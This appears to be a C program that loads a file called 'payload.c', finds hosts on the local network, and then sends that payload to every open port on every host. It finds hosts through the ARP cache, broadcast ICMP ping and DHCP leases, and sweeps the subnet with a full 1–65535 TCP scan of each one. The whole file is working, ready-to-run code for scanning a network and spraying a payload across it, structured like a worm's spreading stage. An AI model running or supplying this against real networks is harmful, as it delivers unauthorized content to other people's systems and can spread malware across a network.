#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>
#include <errno.h>
#include <dirent.h>
#include <arpa/inet.h>
#include <sys/socket.h>
#include <sys/select.h>
#include <netinet/in.h>
#include <ifaddrs.h>
#include <net/if.h>

// Config
#define TARGET_FILE "payload.c"
#define MIN_PREFIX 16  // minimum CIDR num, keep in mind the lower the LARGER
#define MAX_CANDIDATES 256
#define HOST_TIMEOUT_S 2
#define PORTSCAN_TIMEOUT_MS 300

typedef struct {
    char ips[MAX_CANDIDATES][INET_ADDRSTRLEN];
    int count;
} host_list_t;

static void list_add(host_list_t *list, const char *ip)
{
    for (int i = 0; i < list->count; i++)
        if (strcmp(list->ips[i], ip) == 0) return;
    if (list->count < MAX_CANDIDATES)
        strncpy(list->ips[list->count++], ip, INET_ADDRSTRLEN - 1);
}


static void sample_arp(host_list_t *out)
{
    FILE *f = fopen("/proc/net/arp", "r");
    if (!f) { printf("    [arp] not readable\n"); return; }

    char line[256];
    fgets(line, sizeof(line), f);
    while (fgets(line, sizeof(line), f)) {
        char ip[INET_ADDRSTRLEN];
        unsigned int hw_type, flags;
        char hw_addr[18], mask[16], dev[16];
        if (sscanf(line, "%15s %x %x %17s %15s %15s",
                   ip, &hw_type, &flags, hw_addr, mask, dev) == 6 && (flags & 0x2)) {
            list_add(out, ip);
            printf("    [arp] %s\n", ip);
        }
    }
    fclose(f);
}

static uint16_t icmp_checksum(uint16_t *data, int len)
{
    uint32_t sum = 0;
    while (len > 1) { sum += *data++; len -= 2; }
    if (len) sum += *(uint8_t *)data;
    sum = (sum >> 16) + (sum & 0xFFFF);
    sum += (sum >> 16);
    return (uint16_t)~sum;
}

static void sample_broadcast_ping(host_list_t *out)
{
    int raw = socket(AF_INET, SOCK_RAW, IPPROTO_ICMP);
    if (raw < 0) { printf("    [ping] needs root, skipping\n"); return; }

    int yes = 1;
    setsockopt(raw, SOL_SOCKET, SO_BROADCAST, &yes, sizeof(yes));

    struct in_addr bcast = { .s_addr = htonl(INADDR_BROADCAST) };
    struct ifaddrs *ifaddr, *ifa;
    if (getifaddrs(&ifaddr) == 0) {
        for (ifa = ifaddr; ifa; ifa = ifa->ifa_next) {
            if (!ifa->ifa_addr || ifa->ifa_addr->sa_family != AF_INET) continue;
            if (ifa->ifa_flags & IFF_LOOPBACK) continue;
            if (!(ifa->ifa_flags & IFF_BROADCAST) || !ifa->ifa_broadaddr) continue;
            bcast = ((struct sockaddr_in *)ifa->ifa_broadaddr)->sin_addr;
            break;
        }
        freeifaddrs(ifaddr);
    }

    struct { uint8_t type, code; uint16_t cksum, id, seq; }
        pkt = { 8, 0, 0, htons((uint16_t)getpid()), htons(1) };
    pkt.cksum = icmp_checksum((uint16_t *)&pkt, sizeof(pkt));

    struct sockaddr_in dst = { .sin_family = AF_INET, .sin_addr = bcast };
    printf("    [ping] broadcast -> %s\n", inet_ntoa(bcast));
    sendto(raw, &pkt, sizeof(pkt), 0, (struct sockaddr *)&dst, sizeof(dst));

    fd_set rset;
    struct timeval tv = { .tv_sec = HOST_TIMEOUT_S };
    uint8_t buf[1024];
    for (;;) {
        FD_ZERO(&rset); FD_SET(raw, &rset);
        if (select(raw + 1, &rset, NULL, NULL, &tv) <= 0) break;
        struct sockaddr_in src; socklen_t slen = sizeof(src);
        ssize_t n = recvfrom(raw, buf, sizeof(buf), 0, (struct sockaddr *)&src, &slen);
        if (n < 21 || buf[20] != 0) continue;
        char sip[INET_ADDRSTRLEN];
        inet_ntop(AF_INET, &src.sin_addr, sip, sizeof(sip));
        list_add(out, sip);
        printf("    [ping] reply from %s\n", sip);
    }
    close(raw);
}

static void parse_dhcp_file(const char *path, int systemd_fmt, host_list_t *out)
{
    FILE *f = fopen(path, "r");
    if (!f) return;
    char line[256], ip[INET_ADDRSTRLEN];
    while (fgets(line, sizeof(line), f)) {
        int hit = systemd_fmt
            ? sscanf(line, "ROUTER=%15s", ip)
            : sscanf(line, " option routers %15[^;];", ip);
        if (hit == 1) {
            list_add(out, ip);
            printf("    [dhcp] gateway %s (from %s)\n", ip, path);
        }
    }
    fclose(f);
}

static void sample_dhcp(host_list_t *out)
{
    parse_dhcp_file("/var/lib/dhcp/dhclient.leases", 0, out);
    parse_dhcp_file("/var/lib/dhcpcd/dhcpcd.leases", 0, out);

    DIR *d = opendir("/run/systemd/netif/leases");
    if (!d) { printf("    [dhcp] /run/systemd/netif/leases not readable\n"); return; }
    struct dirent *de;
    while ((de = readdir(d))) {
        if (de->d_name[0] == '.') continue;
        char path[300];
        snprintf(path, sizeof(path), "/run/systemd/netif/leases/%s", de->d_name);
        parse_dhcp_file(path, 1, out);
    }
    closedir(d);
}

/* ------------------------------------------------------------------ */
/* Subnet detection */
/* ------------------------------------------------------------------ */

typedef struct {
    uint32_t network;
    uint32_t mask;
    int prefix;
} subnet_t;

static subnet_t discover_subnet(void)
{
    subnet_t sub = {0};
    struct ifaddrs *ifaddr, *ifa;
    if (getifaddrs(&ifaddr) != 0) { perror("getifaddrs"); return sub; }

    for (ifa = ifaddr; ifa; ifa = ifa->ifa_next) {
        if (!ifa->ifa_addr || ifa->ifa_addr->sa_family != AF_INET) continue;
        if (ifa->ifa_flags & IFF_LOOPBACK) continue;
        if (!ifa->ifa_netmask) continue;

        uint32_t my_ip = ntohl(((struct sockaddr_in *)ifa->ifa_addr)->sin_addr.s_addr);
        uint32_t mask = ntohl(((struct sockaddr_in *)ifa->ifa_netmask)->sin_addr.s_addr);
        sub.mask = mask;
        sub.network = my_ip & mask;
        sub.prefix = __builtin_popcount(mask);
        break;
    }
    freeifaddrs(ifaddr);
    return sub;
}

/* ------------------------------------------------------------------ */
/* Port scanning and file delivery */
/* ------------------------------------------------------------------ */

static int port_open(const char *ip, uint16_t port, int timeout_ms)
{
    int sock = socket(AF_INET, SOCK_STREAM, 0);
    if (sock < 0) { perror("socket"); exit(1); }

    fcntl(sock, F_SETFL, fcntl(sock, F_GETFL, 0) | O_NONBLOCK);

    struct sockaddr_in dst = {0};
    dst.sin_family = AF_INET;
    dst.sin_port = htons(port);
    inet_pton(AF_INET, ip, &dst.sin_addr);

    int ret = connect(sock, (struct sockaddr *)&dst, sizeof(dst));
    if (ret < 0 && errno != EINPROGRESS) { close(sock); return 0; }

    fd_set wset; FD_ZERO(&wset); FD_SET(sock, &wset);
    struct timeval tv = {
        .tv_sec = timeout_ms / 1000,
        .tv_usec = (timeout_ms % 1000) * 1000
    };
    if (select(sock + 1, NULL, &wset, NULL, &tv) <= 0) { close(sock); return 0; }

    int err = 0; socklen_t elen = sizeof(err);
    getsockopt(sock, SOL_SOCKET, SO_ERROR, &err, &elen);
    close(sock);
    return err == 0;
}

static uint8_t *read_file(const char *path, size_t *out_len)
{
    FILE *f = fopen(path, "rb");
    if (!f) { perror(path); exit(1); }
    fseek(f, 0, SEEK_END);
    long sz = ftell(f);
    rewind(f);
    uint8_t *buf = malloc(sz);
    if (!buf) { perror("malloc"); exit(1); }
    if (fread(buf, 1, sz, f) != (size_t)sz) { perror("fread"); exit(1); }
    fclose(f);
    *out_len = (size_t)sz;
    return buf;
}

static void send_file_to(const char *ip, uint16_t port,
                         const uint8_t *data, size_t len)
{
    int sock = socket(AF_INET, SOCK_STREAM, 0);
    if (sock < 0) { perror("socket"); exit(1); }

    struct sockaddr_in dst = {0};
    dst.sin_family = AF_INET;
    dst.sin_port = htons(port);
    inet_pton(AF_INET, ip, &dst.sin_addr);

    if (connect(sock, (struct sockaddr *)&dst, sizeof(dst)) < 0) {
        close(sock); return;
    }
    printf("[*] connected to %s:%u, sending %zu bytes\n", ip, port, len);
    uint32_t nlen = htonl((uint32_t)len);
    send(sock, &nlen, sizeof(nlen), 0);
    send(sock, data, len, 0);
    printf("[+] done -> port %u\n", port);
    close(sock);
}

/* Full port scan — no assumptions, sends to every open port found. */
static void probe_host(const char *ip, const uint8_t *data, size_t len)
{
    printf("[*] scanning %s\n", ip);
    for (uint32_t port = 1; port <= 65535; port++) {
        if (port_open(ip, (uint16_t)port, PORTSCAN_TIMEOUT_MS)) {
            printf("[+] %s:%u open\n", ip, port);
            send_file_to(ip, (uint16_t)port, data, len);
        }
    }
}

/* ------------------------------------------------------------------ */
/* Main */
/* ------------------------------------------------------------------ */

int main(void)
{
    size_t file_len;
    uint8_t *file_data = read_file(TARGET_FILE, &file_len);
    printf("[*] loaded %s (%zu bytes)\n", TARGET_FILE, file_len);

    /* Phase 1: sample the network for immediately visible hosts. */
    host_list_t priority = {0};
    printf("[*] sampling network\n");
    printf("[*] ARP cache\n"); sample_arp(&priority);
    printf("[*] broadcast ping\n"); sample_broadcast_ping(&priority);
    printf("[*] DHCP leases\n"); sample_dhcp(&priority);
    printf("[*] %d priority candidate(s)\n", priority.count);

    for (int i = 0; i < priority.count; i++)
        probe_host(priority.ips[i], file_data, file_len);

    /* Phase 2: sweep the full local subnet. */
    subnet_t sub = discover_subnet();

    /* There is a possible fallback for all IP addresses but I think there are some big
       concerning issues with that so lets just try to keep it to local private IPs
       that we are looking for */
    if (sub.prefix == 0) {
        fprintf(stderr, "[!] could not determine subnet, stopping after priority candidates\n");
        free(file_data);
        return 1;
    }
    if (sub.prefix < MIN_PREFIX) {
        fprintf(stderr, "[!] subnet /%d too large to enumerate safely (min /%d)\n",
                sub.prefix, MIN_PREFIX);
        free(file_data);
        return 1;
    }

    uint32_t bcast = sub.network | ~sub.mask;
    uint32_t nhosts = ~sub.mask - 1;
    printf("[*] sweeping subnet %s/%d (%u hosts)\n",
           inet_ntoa((struct in_addr){ .s_addr = htonl(sub.network) }),
           sub.prefix, nhosts);

    for (uint32_t h = sub.network + 1; h < bcast; h++) {
        char ip[INET_ADDRSTRLEN];
        inet_ntop(AF_INET, &(struct in_addr){ .s_addr = htonl(h) }, ip, sizeof(ip));

        int already_done = 0;
        for (int i = 0; i < priority.count; i++)
            if (strcmp(priority.ips[i], ip) == 0) { already_done = 1; break; }
        if (already_done) continue;

        probe_host(ip, file_data, file_len);
    }

    free(file_data);
    return 0;
}
